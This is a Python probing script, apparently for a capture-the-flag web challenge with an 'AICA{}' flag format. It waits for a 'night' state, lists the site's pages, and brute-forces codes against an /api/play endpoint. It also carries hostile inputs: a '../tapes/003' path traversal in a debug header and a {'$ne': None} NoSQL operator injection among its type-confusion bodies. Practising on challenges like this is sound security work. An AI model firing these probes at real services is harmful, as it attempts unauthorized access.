import json, time, requests, urllib3
urllib3.disable_warnings()
BASE="https://dead-air-5e8d7014d60f.136-85-90-197.sslip.io"
s=requests.Session(); s.verify=False
def st():
    r=s.get(BASE+"/api/status", timeout=15); return r.status_code, dict(r.headers), r.text
def play(body, headers=None):
    r=s.post(BASE+"/api/play", json=body, headers=headers or {}, timeout=15)
    return r.status_code, dict(r.headers), r.text[:400]
# wait for night
print("waiting for night...", flush=True)
night=False
for i in range(120):
    code,h,t=st()
    try: j=json.loads(t)
    except: j={}
    if i%5==0: print(f"  {j.get('station_time')} shift={j.get('shift')}", flush=True)
    if j.get("shift")=="night operator":
        night=True; print("=== NIGHT ===", json.dumps(j), "hdr x-deck=",h.get("x-deck"), flush=True); break
    time.sleep(1)
if not night:
    print("did not reach night", flush=True); raise SystemExit

# capture night surface
def get(path):
    r=s.get(BASE+path, timeout=15); return r.status_code, dict(r.headers), r.text
for p in ["/","/guide","/api/status","/tapes/000","/tapes/001","/tapes/002","/tapes/003","/tapes/vault","/static/remote-manual.txt"]:
    c,h,t=get(p)
    print(f"\nGET {p} -> {c} len={len(t)} x-deck={h.get('x-deck')} x-station-time={h.get('x-station-time')}", flush=True)
    # look for flag-like
    import re
    for f in re.findall(r"AICA\{[^}]*\}", t): print("   FLAGLIKE:",f,flush=True)
    if p in ("/","/guide"): 
        # print comments
        for line in t.splitlines():
            if '<!--' in line or '<!--' in t[:2000]: pass
    if c==200 and len(t)<1500: print("   BODY:",t[:600],flush=True)

print("\n=== play probes at night ===", flush=True)
codes=["CH3-0000-RESET","","AFTER HOURS","NIGHT","VAULT","STATION KEY","22:00","2200","0000","000","003",
       "CH3-2200-RESET","night operator","NIGHTOPERATOR","old deck","olddeck","station","key"]
for c in codes:
    print(f"code={c!r:20} ->", play({"code":c})[2], flush=True)
print("\n=== header probes ===", flush=True)
for v in ["0","1","2","3","003","vault","night","old","CH3-0000-RESET","../tapes/003"]:
    print(f"X-Debug-Tape={v!r:18} ->", play({"code":"CH3-0000-RESET"},{"X-Debug-Tape":v})[2], flush=True)
print("\n=== type confusion ===", flush=True)
for body in [{"code":None},{"code":123},{"code":["CH3-0000-RESET"]},{"code":{"$ne":None}},
             {"code":["a","b","c"]},{"code":True},{"code":"CH3-0000-RESET","x":1}]:
    print(f"body={body} ->", play(body)[2], flush=True)
